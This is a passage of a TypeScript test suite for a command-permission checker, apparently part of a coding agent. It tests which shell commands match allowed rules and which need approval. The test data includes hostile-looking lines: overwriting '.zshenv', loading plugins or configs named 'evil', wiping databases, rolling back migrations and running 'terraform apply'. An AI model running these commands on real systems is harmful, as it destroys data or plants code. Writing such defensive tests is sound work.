      ['npm run build -- --env=production', 'npm run build'],
      ['npm run build:web -- --env=production', 'npm run build:web'],
      ['node scripts/build.mjs --env=production', 'node scripts/build.mjs'],
      ['./gradlew build -Penv=prod', './gradlew build'],
      ['./gradlew build -P env=prod', './gradlew build'],
      ['./gradlew flywayMigrate -P env=staging', './gradlew flywayMigrate'],
      ['turbo run build test --filter web -- --env production', 'turbo run build'],
      ['nx build web --env=production', 'nx build'],
      ['docker build --target production .', 'docker build'],
      ['npm test -- --env=production', 'npm test'],
      ['./build.sh --force', './build.sh'],
      ['git revert abc', 'git revert'],
      ['npx sst dev --stage dev', 'npx sst dev'],
      ['npx wrangler dev -e dev', 'npx wrangler dev'],
      ['npx wrangler dev -e products', 'npx wrangler dev'],
      ['go list -e ./cmd/live-server', 'go list'],
      ['go run ./cmd/web -enable-live-reload', 'go run ./cmd/web'],
      ['mvn test -e --projects=live-api', 'mvn test'],
      ['mvn spring-boot:run -e --projects=live-api', 'mvn spring-boot:run'],
      ['npm run build -- --stage prod', 'npm run build'],
      ['./gradlew build -Denv=prod', './gradlew build'],
      ['mvn package -Pprod', 'mvn package'],
      ['./mvnw -q verify -P prod -DskipTests', './mvnw verify'],
      ['mvn compile -Pdev,prod', 'mvn compile'],
      ['mvn package -T 1C -Pprod', 'mvn package'],
      ['mvn package --threads 4 -f api/pom.xml -s settings.xml -Pprod', 'mvn package'],
      ['mvn spring-boot:run -Pdev', 'mvn spring-boot:run'],
      ["mvn spring-boot:run -P '!prod'", 'mvn spring-boot:run'],
      ['mvn spring-boot:run -Pdev,-eu-prod', 'mvn spring-boot:run'],
      ['npm test prod', 'npm test'],
      ['npm run lint prod', 'npm run lint'],
      ['./run.sh build prod', './run.sh build'],
      ['./run.sh migrate live-data', './run.sh migrate'],
      // A branch, a file, a test or a service.
      ['git diff prod', 'git diff'],
      ['git log production', 'git log'],
      ['git grep -e prod', 'git grep'],
      ['git ls-files --stage prod', 'git ls-files'],
      ['npx vitest live', 'npx vitest'],
      ['pnpm vitest live', 'pnpm vitest'],
      ['.venv/bin/pytest live', '.venv/bin/pytest'],
      ['node_modules/.bin/mocha test live', 'node_modules/.bin/mocha test'],
      ['pytest -k prod', 'pytest'],
      ['bundle exec rspec -e live', 'bundle exec rspec'],
      ['npx @biomejs/biome check prod', 'npx @biomejs/biome'],
      ['npx cdk synth prod', 'npx cdk synth'],
      ['cargo test prod', 'cargo test'],
      ['cargo run -- live.txt', 'cargo run'],
      ['deno task test prod', 'deno task test'],
      ['deno test prod', 'deno test'],
      ['pnpm why live', 'pnpm why'],
      ['docker compose up prod', 'docker compose up'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
  })
  it('takes the name of a test or a model after a task for what it is', () => {
    for (const [rule, args] of [
      ['uv run dbt test', '--select fresh_orders'],
      ['uv run dbt run', '--select drop_offs'],
      ['uv run dbt run', '-s drop_offs'],
      ['uv run dbt run', '--exclude console'],
      ['cargo nextest run', 'fresh_start'],
      ['cargo nextest run', 'console'],
      ['./manage.py test', 'fresh_start'],
    ] as const)
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toEqual([])
    for (const [rule, args] of [
      ['uv run dbt run', '--select orders --full-refresh'],
      ['scripts/db.sh all', 'wipe'],
      ['scripts/db.sh all', 'wipe-cache'],
      ['scripts/db.sh all', 'migrate:fresh'],
    ] as const)
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toBeNull()
  })
  it('asks each time for a grave task of a group of tasks', () => {
    expect(missing('uv run flask db migrate')).toEqual(['uv run flask db'])
    for (const [rule, args] of [
      ['uv run flask db', 'upgrade'],
      ['uv run flask db', '-d migrations upgrade'],
      ['uv run flask db', '--sql upgrade'],
      ['dotnet ef database', 'update 0'],
      ['cargo sqlx database', 'create'],
    ] as const)
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toBeNull()
    // Those are names of tests and apps.
    for (const [rule, args] of [
      ['./manage.py test', 'login'],
      ['./manage.py migrate', 'auth'],
      ['./manage.py makemigrations', 'api'],
      ['./vendor/bin/sail pytest', '-k login'],
    ] as const)
      expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toEqual([])
  })
  it('asks each time for a migration that may go back', () => {
    for (const start of [
      ...['python manage.py', './manage.py', 'uv run manage.py', 'uv run python manage.py', 'uv run django-admin'],
      ...['php bin/console doctrine:migrations:', 'vendor/bin/phinx'],
    ]) {
      const rule = `${start}${start.endsWith(':') ? '' : ' '}migrate`
      for (const args of ['', 'auth', '--noinput', '-v 2', 'auth --verbosity=2'])
        expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toEqual([])
      for (const args of [
        'shop zero',
        'shop 0001',
        'shop 0001_initial --noinput',
        'first',
        'prev',
        '-t 0',
        '--target=0',
      ])
        expect(missing(`${rule} ${args}`, rule), `${rule} ${args}`).toBeNull()
    }
    for (const [rule, args] of [
      ['pnpm knex', 'migrate:down'],
      ['pnpm sequelize-cli', 'db:migrate:undo:all'],
      ['npx sequelize-cli', 'db:seed:undo'],
      ['bin/goose postgres', 'down-to 0'],
      ['bin/goose', 'redo'],
      ['go tool goose', 'down'],
      ['go tool goose', 'postgres down-to 0'],
      ['bin/rails', 'db:migrate:redo'],
      ['uv run manage.py migrate_schemas', 'shop zero'],
      ['just migrate', 'shop zero'],
      ['just run migrate', 'zero'],
      ['uv run just migrate', 'shop 0001'],
      ['make migrate', 'zero'],
      ['rake db:migrate', 'zero'],
      ['npm run migrate', '-- shop zero'],
      ['npm run migrate', '-w api -- zero'],
      ['pnpm migrate', 'shop zero'],
      ['pnpm --filter api migrate', 'zero'],
      ['yarn migrate', '--to 0'],
      ['uv run manage.py migrate_schemas', '--schema=a shop 0001'],
      // Symfony takes the start of each part of a name.
      ['bin/console d:m:m', 'first'],
      ['bin/console doctrine:mig:mig', 'prev'],
      ['vendor/bin/phinx mi', '-t 0'],
      ['php bin/console doctrine:migrations:migrate', 'current-1'],
      ['vendor/bin/phinx migrate', '--date=2020-01-01'],
      ['vendor/bin/phinx migrate', '-d 2020-01-01'],
      ['vendor/bin/phinx migrate', '-d20200101'],
      ['vendor/bin/phinx migrate', "--date='2020-01-01 10:00'"],
    ] as const)
      expect(missingRules(`${rule} ${args}`, [rule, `${rule} ${args}`], '/repo'), `${rule} ${args}`).toBeNull()
    for (const args of ['', 'latest', 'next', 'current+1'])
      expect(missing(`bin/console d:m:m ${args}`, 'bin/console d:m:m'), args).toEqual([])
    expect(missing('./manage.py migrate_schemas --shared', './manage.py migrate_schemas')).toEqual([])
    expect(missing('pnpm knex migrate:latest', 'pnpm knex')).toEqual([])
    for (const [line, rule] of [
      ['just migrate shop', 'just migrate'],
      ['make migrate -j 4', 'make migrate'],
      ['npm run migrate -- --name add_users', 'npm run migrate'],
      ['npm run migrate:latest', 'npm run migrate:latest'],
      ['npm run migrate -w prod', 'npm run migrate'],
      ['npm run build -w api -- production', 'npm run build'],
      ['npm run dev -- --port 3000', 'npm run dev'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
    expect(missing('go tool goose up', 'go tool goose')).toEqual(['go tool goose up'])
    expect(missing('go tool cover -func=c.out')).toEqual(['go tool cover'])
  })
  it('names the task of artisan, however it is started', () => {
    for (const tool of ['./artisan', 'php artisan', 'php ./artisan', './vendor/bin/sail artisan']) {
      expect(missing(`${tool} test --filter=a`), tool).toEqual([`${tool} test`])
      expect(missing(`${tool} test tests/a.php`, `${tool} test`), tool).toEqual([])
      expect(missing(`${tool} route:list`, `${tool} test`), tool).toEqual([`${tool} route:list`])
      expect(missing(`${tool} migrate`), tool).toEqual([`${tool} migrate`])
      expect(isStillRule(tool, '/repo'), tool).toBe(false)
      for (const task of [
        ...['db:wipe', 'migrate:fresh', 'migrate:refresh', 'migrate:reset', 'migrate:rollback', 'queue:clear'],
        ...['tinker', 'db', 'down', 'vendor:publish', 'install:api', '--env=x test', ''],
      ])
        expect(missingRules(`${tool} ${task}`, [tool, `${tool} ${task}`], '/repo'), `${tool} ${task}`).toBeNull()
    }
    // There it is another script.
    for (const tool of ['php artisan', './artisan'])
      expect(missing(`cd docs && ${tool} test`, `${tool} test`), tool).toBeNull()
  })
  it('judges what Python starts with -m as if it stood there by itself', () => {
    for (const python of ['python', 'python3', '.venv/bin/python', 'uv run python', 'poetry run python3']) {
      for (const [args, tool] of [
        ['pytest -q tests/test_deploy.py -k deploy', 'pytest'],
        ['mypy --strict src', 'mypy'],
        ['ruff check --fix .', 'ruff'],
      ] as const) {
        const rule = `${python} -m ${tool}`
        expect(missing(`${python} -m ${args}`), rule).toEqual([rule])
        expect(missing(`${python} -m ${args}`, rule), rule).toEqual([])
      }
      for (const args of [
        '-m pytest -p evil',
        '-m pytest --rootdir=docs',
        '-m pytest ../other',
        '-m ruff check --config docs/x.toml',
        '-c pytest',
        '-m pip install x',
        '-m http.server',
        '-m pytest_evil',
        '-X x -m pytest',
        '-m',
        '',
      ])
        expect(missingRules(`${python} ${args}`, [python, `${python} -m pytest`], '/repo'), args).toBeNull()
      // Python looks for the module in the folder first.
      expect(missing(`cd docs && ${python} -m pytest`, `${python} -m pytest`), python).toBeNull()
    }
    expect(missing('docs/python -m pytest')).toBeNull()
    expect(missing('"python -m pytest" x')).toBeNull()
  })
  it('allows running the project’s own program, and what only checks Terraform', () => {
    for (const [line, rule] of [
      ['cargo run', 'cargo run'],
      ['cargo run --release', 'cargo run'],
      ['cargo run --bin=web -- --port 80 src/a.txt', 'cargo run'],
      ['cargo run -- list', 'cargo run'],
      ['terraform validate', 'terraform validate'],
      ['terraform fmt -recursive modules', 'terraform fmt'],
    ] as const) {
      expect(missing(line), line).toEqual([rule])
      expect(missing(line, rule), line).toEqual([])
    }
    for (const line of [
      'cargo run -- drop',
      'cargo run db drop',
      'cargo run --bin=reset-db',
      'cargo run --manifest-path=docs/Cargo.toml',
      'cargo run -- ../x',
      'terraform -chdir=docs validate',
      'terraform fmt ../x',
      'terraform',
      'terraform plan',
      'terraform apply',
      'terraform state rm x',
    ])
      expect(missingRules(line, ['cargo run', 'terraform', 'terraform fmt'], '/repo'), line).toBeNull()
  })
  it('names the program that cargo runs, when it is given by name', () => {
    for (const [line, rule] of [
      ['cargo run --bin api', 'cargo run --bin api'],
      ['cargo run -p cli -- --help', 'cargo run -p cli'],
      ['cargo run --package cli --release -- list', 'cargo run --package cli'],
      ['cargo run --example hello', 'cargo run --example hello'],
    ] as const) {
      expect(missing(line), line).toEqual([rule])
      expect(missing(line, rule), line).toEqual([])
      expect(missing(line, 'cargo run'), line).toEqual([rule])
    }
    for (const line of [
      'cargo run --bin reset-db',
      'cargo run --bin install',
      'cargo run --bin api -- drop',
      'cargo run --bin api -- --env=prod',
      'cargo run --bin api -- ../x',
      'cargo run --bin api -p cli',
      'cargo run --bin api -pcli',
      'cargo run --bin api --package=cli',
      'cargo run --bin api db',
      'cargo run --bin ../x',
      'cargo run --release --bin api',
      'cargo run --target-dir=/x --bin api',
      'cargo run --bin api --target-dir=/x',
      'cargo run --manifest-path=docs/Cargo.toml --bin api',
    ])
      expect(missingRules(line, ['cargo run', 'cargo run --bin api', 'cargo run --bin'], '/repo'), line).toBeNull()
  })
  it('names the script that Python is given, also without a folder or after uv run', () => {
    for (const [line, rule] of [
      ['uv run python scripts/a.py', 'uv run python scripts/a.py'],
      ['poetry run python3 scripts/a.py --fast', 'poetry run python3 scripts/a.py'],
      ['python manage.py test shop', 'python manage.py test'],
      ['uv run python manage.py test', 'uv run python manage.py test'],
      ['python3 a.py', 'python3 a.py'],
    ] as const) {
      expect(missing(line), line).toEqual([rule])
      expect(missing(line, rule), line).toEqual([])
    }
    expect(missing('uv run python manage.py migrate', 'uv run python manage.py test')).toHaveLength(1)
    expect(missing('uv run python scripts/b.py', 'uv run python scripts/a.py')).toHaveLength(1)
    const allowed = ['python', 'uv run python', 'python manage.py test', 'uv run manage.py test', 'uv run python a.py']
    for (const line of [
      'uv run python -c x',
      'uv run python -m shop.load',
      'uv run python -i a.py',
      'uv run python ../a.py',
      'uv run python /x/a.py',
      'uv run python a.py ../x',
      'python reset_db.py',
      'python manage.py flush',
      'uv run python manage.py shell',
      'uv run python manage.py migrate --database=prod',
      'python notes.txt',
      'python /repo/a.py',
      // There it is another script.
      'cd docs && python manage.py test',
      'cd docs && uv run manage.py test',
      'cd docs && uv run python a.py',
      'cd docs && bun index.ts',
    ])
      expect(missingRules(line, allowed, '/repo'), line).toBeNull()
  })
  it('lets everyday options through', () => {
    for (const [line, rule] of [
      ['git log --oneline -5 --follow -- src/a.ts', 'git log'],
      ['git diff --exit-code --stat main...HEAD', 'git diff'],
      ['git diff -- --output=x', 'git diff'],
      ['git diff --stat -- src test', 'git diff'],
      ['git commit -m "Update the api" --amend', 'git commit'],
      ['go test -run TestA -count=1 ./...', 'go test'],
      ['make test -j8 -k', 'make test'],
      ['npm test -- --prefix x', 'npm test'],
      ['npx vitest run api', 'npx vitest'],
      ['pnpm exec tsc --pretty', 'pnpm exec tsc'],
      ['git pull --rebase origin feature/x', 'git pull'],
      ['git pull origin fix/pull/12', 'git pull'],
      ['git fetch --all --prune', 'git fetch'],
      ['git fetch -pq --jobs=4 origin main feature/x --depth 5', 'git fetch'],
      ['git pull', 'git pull'],
      ['git add -A', 'git add'],
      ['git status --short', 'git status'],
      ['git diff --function-context --format=x', 'git diff'],
      ['go build -ldflags "-X main.version=1" ./...', 'go build'],
      ['bun test --bail src', 'bun test'],
      ['rake test --trace', 'rake test'],
      ['docker compose logs web --tail=5', 'docker compose logs'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
  })
  it('asks when a tool would leave the project, load code from any file or write to one', () => {
    for (const [line, rule] of [
      ['eslint -o /Users/me/.zshenv -f ./docs/f.cjs .', 'eslint'],
      ['eslint -o/Users/me/.zshenv .', 'eslint'],
      ['eslint -o README.md .', 'eslint'],
      ['eslint --output-file=README.md .', 'eslint'],
      ['eslint -c docs/e.mjs .', 'eslint'],
      ['eslint --cache-file src/x.ts src', 'eslint'],
      ['prettier --cache --cache-location=src/index.ts src', 'prettier'],
      ['mypy --config-file docs/x.ini src', 'mypy'],
      ['eslint --rulesdir docs .', 'eslint'],
      ['npx eslint -f ./docs/f.cjs .', 'npx eslint'],
      ['./node_modules/.bin/eslint -f ./docs/f.cjs .', './node_modules/.bin/eslint'],
      ['yarn workspace web eslint -f ./f.cjs .', 'yarn workspace web eslint'],
      ['tsc -p docs/evil --outDir /Users/me/Library', 'tsc'],
      ['tsc --outdir docs', 'tsc'],
      ['tsc -outFile docs/x.js', 'tsc'],
      ['tsc -p ../other', 'tsc'],
      ['tsc @docs/options.txt', 'tsc'],
      ['prettier --write /Users/me/other/x.ts', 'prettier'],
      ["prettier --write '~/x.ts'", 'prettier'],
      ['pnpm exec prettier --plugin=./e.mjs a', 'pnpm exec prettier'],
      ['jest --config docs/e.cjs', 'jest'],
      ['npx vitest@4 run --config ./docs/e.ts', 'npx vitest@4'],
      ['vitest run --config file:///tmp/vitest.config.ts', 'vitest'],
      ['vitest run --reporter=./e.ts', 'vitest'],
      ['vitest run --outputFile.junit=src/a.ts', 'vitest'],
      ['vitest run --coverage.reportsDirectory=src', 'vitest'],
      ['vitest run --environment ./docs/e.mjs', 'vitest'],
      ['vitest run --pool=./docs/e.mjs', 'vitest'],
      ['vitest run --execArgv=--import=./docs/e.mjs', 'vitest'],
      ['vitest run --sequence.sequencer=./docs/e.mjs', 'vitest'],
      ['vitest run --coverage.custom-provider-module=./docs/e.mjs', 'vitest'],
      ['vitest run --diff ./docs/e.mjs', 'vitest'],
      ['jest --testRunner=./docs/e.js', 'jest'],
      ['jest --env ./docs/e.js', 'jest'],
      ['playwright test --output src', 'playwright'],
      ['ruff check --output-file x', 'ruff'],
      ['mypy --python-exec ./evil src', 'mypy'],
      ['pytest -p evil', 'pytest'],
      ['pytest -qp evil', 'pytest'],
      ['uv run pytest --rootdir=docs', 'uv run pytest'],
      ['pytest --cov-report=xml:/x', 'pytest'],
      ['npm run lint -- -o /x', 'npm run lint'],
      ['npm run lint -- --out=../x', 'npm run lint'],
      ['node scripts/build.mjs --out /x', 'node scripts/build.mjs'],
      ['cargo test --target-dir /x', 'cargo test'],
    ] as const)
      expect(missing(line, rule), line).toBeNull()
  })
  it('lets the tools of every day do their work', () => {
    for (const [line, rule] of [
      ['tsc --noEmit', 'tsc'],
      ['tsc --noEmit -p tsconfig.json', 'tsc'],
      ['tsc -p packages/web/tsconfig.build.json --noEmit', 'tsc'],
      ['tsc -b packages/web --pretty false', 'tsc'],
      ['eslint src --fix --max-warnings=0 --ext .ts,.tsx', 'eslint'],
      ['eslint -c eslint.config.js -f json src', 'eslint'],
      ['eslint --no-config-lookup --cache .', 'eslint'],
      ['eslint /repo/src/a.ts', 'eslint'],
      ['prettier --check .', 'prettier'],
      ['prettier -c src --plugin=prettier-plugin-tailwindcss', 'prettier'],
      ['vitest run test/a.test.ts -t "some name" --reporter=verbose --coverage', 'vitest'],
      ['npx vitest run --config ./vitest.config.ts --reporter dot', 'npx vitest'],
      ['vitest run --environment jsdom --pool=forks --poolOptions.forks.singleFork', 'vitest'],
      ['jest --env=jsdom', 'jest'],
      ['jest --config=jest.config.js -i --coverage src/a.test.js', 'jest'],
      ['npx playwright test a.spec.ts -g "opens /home" --workers=1 --reporter=line', 'npx playwright'],
      ['pytest -q tests/test_a.py::test_b', 'pytest'],
      ['pytest -xvs -p no:cacheprovider -k "a or b" --tb=short', 'pytest'],
      ['uv run ruff check --fix .', 'uv run ruff'],
      ['mypy --strict --python-version 3.13 src', 'mypy'],
      ['mypy src --config-file mypy.ini', 'mypy'],
      ['mypy --config-file=pyproject.toml src', 'mypy'],
      ['phpunit --configuration phpunit.xml', 'phpunit'],
      ['eslint --cache --cache-location node_modules/.cache/eslint src', 'eslint'],
      ['prettier --cache --cache-location=.prettiercache src', 'prettier'],
      ['biome check --write src', 'biome'],
      ["xcodebuild -scheme App -destination 'platform=iOS Simulator,name=iPhone 17' test", 'xcodebuild'],
      ['npm test -- src/a.test.ts', 'npm test'],
      ['npm test -- --url=http://localhost:3000/x', 'npm test'],
      ['npm run lint -- --config docs/x.js', 'npm run lint'],
      ['go test ./...', 'go test'],
      ['git log -3 -- /repo/src ../x', 'git log'],
      ['cd /repo/a && tsc && cd /repo/b && tsc', 'tsc'],
      ['cd packages/a && tsc --noEmit', 'tsc'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
  })
  it('has none for what Playwright does besides tests: it installs, records or serves', () => {
    for (const start of [
      ...['playwright', 'npx playwright', 'pnpm playwright', 'pnpm exec playwright', 'npm exec playwright'],
      ...['yarn playwright', 'yarn workspace web playwright', 'pnpm --filter web playwright', 'uv run playwright'],
      ...['./node_modules/.bin/playwright', './vendor/bin/sail playwright'],
    ]) {
      const what = ['install', 'install --with-deps chromium', 'uninstall', 'codegen', 'run-server', '--x install']
      for (const args of what) expect(missingRules(`${start} ${args}`, [start], '/repo'), `${start} ${args}`).toBeNull()
      for (const args of ['test', 'test install', '--version', 'show-report', 'merge-reports blobs'])
        expect(missing(`${start} ${args}`, start), `${start} ${args}`).toEqual([])
      expect(isStillRule(start, '/repo'), start).toBe(true)
    }
    // A script of the project may be called that.
    for (const [line, rule] of [
      ['npm run playwright tests/a.spec.ts', 'npm run playwright'],
      ['npm run playwright -- a.spec.ts --headed', 'npm run playwright'],
      ['pnpm playwright tests/a.spec.ts', 'pnpm playwright'],
    ] as const)
      expect(missing(line, rule), line).toEqual([])
    // There the folder is npm's, and what follows it Playwright's.
    for (const args of ['install', '-- install', '-w ./packages/web install', '--prefix ./web install'])
      expect(missingRules(`npm run playwright ${args}`, ['npm run playwright'], '/repo'), args).toBeNull()
    for (const line of ['npx playwright@1.50 install', 'npx --yes playwright install'])
      expect(missingRules(line, ['npx playwright', 'npx playwright@1.50'], '/repo'), line).toBeNull()
  })
  it('has none for what other tools of one word do when they install, or run a package from elsewhere', () => {
    for (const [tool, ...what] of [
      ['eslint', '--init', '--inspect-config', '--mcp', 'src --init', '-- --init'],
      ['vitest', 'init', 'init browser', 'run init'],
      ['biome', 'upgrade', '--verbose upgrade'],
      ['golangci-lint', 'custom', '-v custom'],
      ['xcodebuild', '-downloadPlatform iOS', '-downloadAllPlatforms', '-downloadComponent MetalToolchain'],
      ['xcodebuild', '-importPlatform a.dmg', '-importComponent x', '-runFirstLaunch', '-license accept'],
    ] as const)
      for (const by of ['', 'npx ', 'pnpm exec ', 'yarn ', 'uv run ', 'pnpm --filter web ']) {
        const start = by + tool
        for (const args of what)
          expect(missingRules(`${start} ${args}`, [start], '/repo'), `${start} ${args}`).toBeNull()
        expect(missing(`${start} src`, start), start).toEqual([])
      }
    expect(missingRules('npx @biomejs/biome upgrade', ['npx @biomejs/biome'], '/repo')).toBeNull()
  })
  it('asks for a script or git when nobody says in which folder it would run', () => {
    expect(missingRules('./run.sh', ['./run.sh'], '/repo', null)).toBeNull()
    expect(missingRules('node scripts/x.js', ['node scripts/x.js'], '/repo', null)).toBeNull()
    expect(missingRules('npm test', ['npm test'], '/repo', null)).toEqual([])
    // Git runs what the config of the folder it is in says.
    expect(missingRules('git status', ['git status'], '/repo', null)).toBeNull()
  })
})
